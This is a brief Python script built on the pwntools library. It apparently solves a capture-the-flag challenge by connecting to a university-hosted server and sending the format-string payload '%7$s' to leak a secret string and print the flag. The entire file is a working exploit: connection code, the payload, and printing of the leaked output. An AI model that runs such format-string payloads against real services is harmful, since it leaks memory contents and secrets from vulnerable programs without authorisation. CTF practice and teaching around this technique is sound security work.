from pwn import *

def find_flag():
    # 1. Connect to the server
    host = "mustard.stt.rnl.tecnico.ulisboa.pt"
    port = 25192
    p = remote(host, port)

    # 2. Construct the payload
    # We found locally that the secret_value pointer is at the 7th position.
    # We use %7$s to read the string at that address.
    payload = b"%7$s"

    # 3. Send the payload
    print(f"Sending payload: {payload}")
    p.sendline(payload)

    # 4. Receive and print the response (the flag)
    # recvall() grabs everything the server sends back until it closes the connection.
    output = p.recvall().decode(errors='ignore')
    print("\n--- Server Output ---")
    print(output)

if __name__ == "__main__":
    find_flag()